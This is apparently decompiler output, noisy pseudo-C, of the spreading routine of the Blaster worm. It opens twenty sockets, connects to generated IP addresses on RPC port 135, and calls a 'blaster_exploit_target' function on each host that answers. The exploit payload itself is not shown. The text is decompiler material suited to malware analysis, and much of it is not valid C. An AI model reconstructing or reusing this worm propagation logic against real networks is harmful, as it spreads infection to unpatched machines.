extern char g_7b31f0;
extern char g_7b5380;
extern unsigned int g_7bff78;
extern unsigned int g_7bff8a;
extern unsigned int g_7bffa2;
extern unsigned int g_7bffbc;
extern void* g_7bffe4;

void VM_1()
{
    int tmp_1158;  // tmp #1158
    int tmp_209;  // tmp #209
    int tmp_225;  // tmp #225
    int tmp_1120;  // tmp #1120
    int tmp_183;  // tmp #183
    char v0;  // [bp-0x180]
    int tmp_180;  // tmp #180
    char v1;  // [bp-0x6c]
    char v2;  // [bp-0x5c]
    char v3;  // [bp-0x4]
    unsigned int v5;  // d
    unsigned int v6;  // id
    unsigned int v7;  // ac
    unsigned int v8;  // eax
    unsigned int v9;  // esi
    unsigned int v10;  // d
    unsigned int v11;  // id
    unsigned int v12;  // ac
    unsigned int v16;  // d
    unsigned int v17;  // id
    unsigned int v18;  // ac
    unsigned int v19;  // d
    unsigned int v20;  // id
    unsigned int v21;  // ac
    unsigned int v25;  // eax
    unsigned int v26;  // esi
    unsigned int v27;  // d
    unsigned int v28;  // id
    unsigned int v29;  // ac
    unsigned int v30;  // d
    unsigned int v31;  // id
    unsigned int v32;  // ac
    unsigned int v33;  // edi
    unsigned int v34;  // d
    unsigned int v35;  // id
    unsigned int v36;  // ac
    unsigned int v37;  // eax
    unsigned int v38;  // d
    unsigned int v39;  // id
    unsigned int v40;  // ac
    unsigned int v41;  // d
    unsigned int v42;  // id
    unsigned int v43;  // ac
    unsigned int v44;  // eax
    unsigned int v48;  // esi
    unsigned int v49;  // d
    unsigned int v50;  // id
    unsigned int v51;  // ac

    memset(&v1, NULL, 0x10);
    htons(135);
    g_7bff8a = 2097734;
    g_7bffe4 = 0;
    do
    {
        v5 = (g_7bff8a >> 10 == 1 ? -1 : 1);
        v6 = (g_7bff8a >> 21 == 1 ? 1 : 0);
        v7 = (g_7bff8a >> 18 == 1 ? 1 : 0);
        v8 = socket(2, 1, 0);
        g_7bffbc = &v3;
        *((unsigned int *)(&v2 + 0x4 * g_7bffe4)) = v8;
        g_7bff8a = [D] x86g_calculate_eflags_all(0x6<32>, eax<4>, 0xffffffff<32>, 0x0<32>) | 514 | v5 & 0x400 | v6 * 0x200000 & 0x200000 | v7 * 0x40000 & 0x40000;
        g_7bff78 = v8;
        if (((char)[D] x86g_calculate_eflags_all(0x6<32>, Load(addr=0x7bff78<32>, size=4, endness=Iend_LE), 0xffffffff<32>, 0x0<32>) & 64))
            goto LABEL_4e6f6e653830363632373430;
        v9 = g_7bffe4;
        v10 = (g_7bff8a >> 10 == 1 ? -1 : 1);
        v11 = (g_7bff8a >> 21 == 1 ? 1 : 0);
        v12 = (g_7bff8a >> 18 == 1 ? 1 : 0);
        ioctlsocket(g_7bff78, 2147772030, g_7bffbc - 388);
        tmp_209 = [D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | v10 & 0x400 | v11 * 0x200000 & 0x200000 | v12 * 0x40000 & 0x40000;
        tmp_1158 = (char)(([D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | v10 & 0x400 | v11 * 0x200000 & 0x200000 | v12 * 0x40000 & 0x40000) >> 10 & 1);
        g_7bff8a = [D] x86g_calculate_eflags_all(0x6<32>, Add(Load(addr=0x7bffe4<32>, size=4, endness=Iend_LE), 0x1<32>), 0x14<32>, 0x0<32>) | 514 | (tmp_1158 ? -1 : 1) & 0x400 | (tmp_209 >> 21 == 1 ? 1 : 0) * 0x200000 & 0x200000 | (tmp_209 >> 18 == 1 ? 1 : 0) * 0x40000 & 0x40000;
        g_7bffe4 = g_7bffe4 + 1;
    } while ((([D] x86g_calculate_eflags_all(0x6<32>, Add(esi<4>, 0x1<32>), 0x14<32>, 0x0<32>) | 514 | (tmp_1158 ? -1 : 1) & 0x400 | (tmp_209 >> 21 == 1 ? 1 : 0) << 21 & 0x200000 | (tmp_209 >> 18 == 1 ? 1 : 0) << 18 & 0x40000) & 128) >> 7 != (([D] x86g_calculate_eflags_all(0x6<32>, Add(esi<4>, 0x1<32>), 0x14<32>, 0x0<32>) | 514 | (tmp_1158 ? -1 : 1) & 0x400 | (tmp_209 >> 21 == 1 ? 1 : 0) << 21 & 0x200000 | (tmp_209 >> 18 == 1 ? 1 : 0) << 18 & 0x40000) & 0x800) >> 11);
    g_7bff8a = 582 | (([D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | v10 & 0x400 | v11 << 21 & 0x200000 | v12 << 18 & 0x40000) >> 10 == 1 ? -1 : 1) & 0x400 | (tmp_209 >> 21 == 1 ? 1 : 0) * 0x200000 & 0x200000 | (tmp_209 >> 18 == 1 ? 1 : 0) * 0x40000 & 0x40000;
    g_7bffe4 = 0;
    do
    {
        v16 = (g_7bff8a >> 10 == 1 ? -1 : 1);
        v17 = (g_7bff8a >> 21 == 1 ? 1 : 0);
        v18 = (g_7bff8a >> 18 == 1 ? 1 : 0);
        blaster_increment_ip();
        tmp_225 = [D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | v16 & 0x400 | v17 * 0x200000 & 0x200000 | v18 * 0x40000 & 0x40000;
        v19 = (([D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | v16 & 0x400 | v17 << 21 & 0x200000 | v18 << 18 & 0x40000) >> 10 == 1 ? -1 : 1);
        v20 = (tmp_225 >> 21 == 1 ? 1 : 0);
        v21 = (tmp_225 >> 18 == 1 ? 1 : 0);
        sprintf(&g_7b5380, &g_7b31f0);
        tmp_1120 = 518 | v19 & 0x400 | v20 * 0x200000 & 0x200000 | v21 * 0x40000 & 0x40000;
        v25 = inet_addr(&g_7b5380);
        g_7bffbc = &v3;
        g_7bff8a = [D] x86g_calculate_eflags_all(0x6<32>, eax<4>, 0xffffffff<32>, 0x0<32>) | 514 | ((518 | v19 & 0x400 | v20 << 21 & 0x200000 | v21 << 18 & 0x40000) >> 10 == 1 ? -1 : 1) & 0x400 | (tmp_1120 >> 21 == 1 ? 1 : 0) * 0x200000 & 0x200000 | (tmp_1120 >> 18 == 1 ? 1 : 0) * 0x40000 & 0x40000;
        g_7bff78 = v25;
        if (((char)[D] x86g_calculate_eflags_all(0x6<32>, Load(addr=0x7bff78<32>, size=4, endness=Iend_LE), 0xffffffff<32>, 0x0<32>) & 64))
            goto LABEL_4e6f6e653830363632373430;
        v26 = g_7bffe4;
        v27 = (g_7bff8a >> 10 == 1 ? -1 : 1);
        v28 = (g_7bff8a >> 21 == 1 ? 1 : 0);
        v29 = (g_7bff8a >> 18 == 1 ? 1 : 0);
        connect(*((int *)(g_7bffe4 * 4 + g_7bffbc - 88)), g_7bffbc - 104, 16);
        g_7bff8a = [D] x86g_calculate_eflags_all(0x6<32>, Add(Load(addr=0x7bffe4<32>, size=4, endness=Iend_LE), 0x1<32>), 0x14<32>, 0x0<32>) | 514 | v27 & 0x400 | v28 * 0x200000 & 0x200000 | v29 * 0x40000 & 0x40000;
        g_7bffe4 = g_7bffe4 + 1;
    } while ((([D] x86g_calculate_eflags_all(0x6<32>, Add(esi<4>, 0x1<32>), 0x14<32>, 0x0<32>) | 514 | v27 & 0x400 | v28 << 21 & 0x200000 | v29 << 18 & 0x40000) & 128) >> 7 != (([D] x86g_calculate_eflags_all(0x6<32>, Add(esi<4>, 0x1<32>), 0x14<32>, 0x0<32>) | 514 | v27 & 0x400 | v28 << 21 & 0x200000 | v29 << 18 & 0x40000) & 0x800) >> 11);
    v30 = (g_7bff8a >> 10 == 1 ? -1 : 1);
    v31 = (g_7bff8a >> 21 == 1 ? 1 : 0);
    v32 = (g_7bff8a >> 18 == 1 ? 1 : 0);
    Sleep(1800);
    g_7bffbc = &v3;
    g_7bff8a = 582 | v30 & 0x400 | v31 * 0x200000 & 0x200000 | v32 * 0x40000 & 0x40000;
    g_7bffe4 = 0;
    do
    {
        v33 = *((int *)(g_7bffe4 * 4 + g_7bffbc - 88));
        v34 = (g_7bff8a >> 10 == 1 ? -1 : 1);
        v35 = (g_7bff8a >> 21 == 1 ? 1 : 0);
        v36 = (g_7bff8a >> 18 == 1 ? 1 : 0);
        v37 = select(0, NULL, g_7bffbc - 368, NULL, g_7bffbc - 400);
        g_7bffbc = &v3;
        g_7bff8a = [D] x86g_calculate_eflags_all(0x6<32>, eax<4>, 0x1<32>, 0x0<32>) | 514 | v34 & 0x400 | v35 * 0x200000 & 0x200000 | v36 * 0x40000 & 0x40000;
        g_7bffa2 = v33;
        g_7bff78 = v37;
        if (((char)[D] x86g_calculate_eflags_all(0x6<32>, Load(addr=0x7bff78<32>, size=4, endness=Iend_LE), 0x1<32>, 0x0<32>) & 64))
        {
            v38 = (g_7bff8a >> 10 == 1 ? -1 : 1);
            v39 = (g_7bff8a >> 21 == 1 ? 1 : 0);
            v40 = (g_7bff8a >> 18 == 1 ? 1 : 0);
            getpeername(g_7bffa2, g_7bffbc - 384, g_7bffbc - 392);
            tmp_183 = [D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | v38 & 0x400 | v39 * 0x200000 & 0x200000 | v40 * 0x40000 & 0x40000;
            v41 = (([D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | v38 & 0x400 | v39 << 21 & 0x200000 | v40 << 18 & 0x40000) >> 10 == 1 ? -1 : 1);
            v42 = (tmp_183 >> 21 == 1 ? 1 : 0);
            v43 = (tmp_183 >> 18 == 1 ? 1 : 0);
            v44 = inet_ntoa(*((int *)&v0));
            tmp_180 = [D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | v41 & 0x400 | v42 * 0x200000 & 0x200000 | v43 * 0x40000 & 0x40000;
            blaster_exploit_target(g_7bffa2, v44);
            g_7bff8a = [D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | (([D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | v41 & 0x400 | v42 << 21 & 0x200000 | v43 << 18 & 0x40000) >> 10 == 1 ? -1 : 1) & 0x400 | (tmp_180 >> 21 == 1 ? 1 : 0) * 0x200000 & 0x200000 | (tmp_180 >> 18 == 1 ? 1 : 0) * 0x40000 & 0x40000;
        }
        v48 = g_7bffe4;
        v49 = (g_7bff8a >> 10 == 1 ? -1 : 1);
        v50 = (g_7bff8a >> 21 == 1 ? 1 : 0);
        v51 = (g_7bff8a >> 18 == 1 ? 1 : 0);
        closesocket(g_7bffa2);
        g_7bffbc = &v3;
        g_7bff8a = [D] x86g_calculate_eflags_all(0x6<32>, Add(Load(addr=0x7bffe4<32>, size=4, endness=Iend_LE), 0x1<32>), 0x14<32>, 0x0<32>) | 514 | (([D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | v49 & 0x400 | v50 << 21 & 0x200000 | v51 << 18 & 0x40000) >> 10 == 1 ? -1 : 1) & 0x400 | (([D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | v49 & 0x400 | v50 << 21 & 0x200000 | v51 << 18 & 0x40000) >> 21 == 1 ? 1 : 0) * 0x200000 & 0x200000 | (([D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | v49 & 0x400 | v50 << 21 & 0x200000 | v51 << 18 & 0x40000) >> 18 == 1 ? 1 : 0) * 0x40000 & 0x40000;
        g_7bffe4 = g_7bffe4 + 1;
    } while ((([D] x86g_calculate_eflags_all(0x6<32>, Add(esi<4>, 0x1<32>), 0x14<32>, 0x0<32>) | 514 | (([D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | v49 & 0x400 | v50 << 21 & 0x200000 | v51 << 18 & 0x40000) >> 10 == 1 ? -1 : 1) & 0x400 | (([D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | v49 & 0x400 | v50 << 21 & 0x200000 | v51 << 18 & 0x40000) >> 21 == 1 ? 1 : 0) << 21 & 0x200000 | (([D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | v49 & 0x400 | v50 << 21 & 0x200000 | v51 << 18 & 0x40000) >> 18 == 1 ? 1 : 0) << 18 & 0x40000) & 128) >> 7 != (([D] x86g_calculate_eflags_all(0x6<32>, Add(esi<4>, 0x1<32>), 0x14<32>, 0x0<32>) | 514 | (([D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | v49 & 0x400 | v50 << 21 & 0x200000 | v51 << 18 & 0x40000) >> 10 == 1 ? -1 : 1) & 0x400 | (([D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | v49 & 0x400 | v50 << 21 & 0x200000 | v51 << 18 & 0x40000) >> 21 == 1 ? 1 : 0) << 21 & 0x200000 | (([D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | v49 & 0x400 | v50 << 21 & 0x200000 | v51 << 18 & 0x40000) >> 18 == 1 ? 1 : 0) << 18 & 0x40000) & 0x800) >> 11);
LABEL_4e6f6e653830363632373430:
    return;
}
